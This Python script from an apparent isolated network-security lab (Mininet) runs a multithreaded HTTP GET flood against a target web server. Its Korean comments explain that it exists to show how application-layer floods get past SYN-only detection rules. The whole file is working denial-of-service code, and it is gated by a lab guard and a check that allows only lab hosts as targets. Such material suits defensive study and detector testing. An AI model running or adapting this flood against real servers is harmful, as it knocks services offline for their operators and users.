"""HTTP GET 플러드 (w04, L7) — 격리 실험용.

공격자가 웹 서버에 정상 TCP 연결을 맺고 GET 요청을 대량으로 보냅니다. SYN 플러드와 달리
연결이 끝까지 성립하므로 SYN만 보는 규칙으로는 웹 요청 폭주와 연결 폭주를 구분할 수 없습니다.

run.py가 Mininet 공격자 호스트 안에서 실행합니다. 직접 실행은 labguard가 막습니다.
"""

from __future__ import annotations

import argparse
import socket
import threading
import time

from env.attacks.labguard import require_lab
from env.hosts import HOSTS

TIMEOUT = 1.0


def get_once(ip: str, port: int) -> bool:
    """GET 한 번. 응답 첫 조각을 받으면 True. 차단된 뒤에는 시간 초과로 False."""
    try:
        with socket.create_connection((ip, port), timeout=TIMEOUT) as s:
            s.sendall(f"GET / HTTP/1.1\r\nHost: {ip}\r\nConnection: close\r\n\r\n".encode())
            return bool(s.recv(1024))
    except OSError:
        return False


def run(ip: str, port: int, rate: float, duration: float, workers: int) -> None:
    lock, start, end = threading.Lock(), time.time(), time.time() + duration
    state = {"next": 0, "ok": 0, "fail": 0}

    def work() -> None:
        while True:
            with lock:                       # n번째 요청의 예정 시각을 나눠 가짐
                due = start + state["next"] / rate
                state["next"] += 1
            if due >= end:
                return
            time.sleep(max(0.0, due - time.time()))
            if time.time() >= end:
                return
            key = "ok" if get_once(ip, port) else "fail"
            with lock:
                state[key] += 1

    threads = [threading.Thread(target=work, daemon=True) for _ in range(workers)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(max(0.0, end + 2 * TIMEOUT - time.time()))
    print(f"http_flood 끝: 응답 {state['ok']}회, 실패 {state['fail']}회 (target={ip}:{port})")


def main() -> None:
    require_lab()
    p = argparse.ArgumentParser(description="HTTP GET 플러드 (격리 실험용)")
    p.add_argument("--iface", required=True, help="run.py 공통 인자 (라우팅을 따르므로 쓰지 않음)")
    p.add_argument("--target-ip", required=True)
    p.add_argument("--target-port", type=int, default=8000)
    p.add_argument("--rate", type=float, default=50.0, help="초당 요청 수")
    p.add_argument("--duration", type=float, default=20.0)
    p.add_argument("--workers", type=int, default=32)
    a = p.parse_args()
    if a.rate <= 0:
        p.error("--rate 는 0보다 커야 합니다")
    if a.target_ip not in {h.ip for h in HOSTS}:
        p.error("실험망 호스트만 대상으로 쓸 수 있습니다")
    run(a.target_ip, a.target_port, a.rate, a.duration, a.workers)


if __name__ == "__main__":
    main()
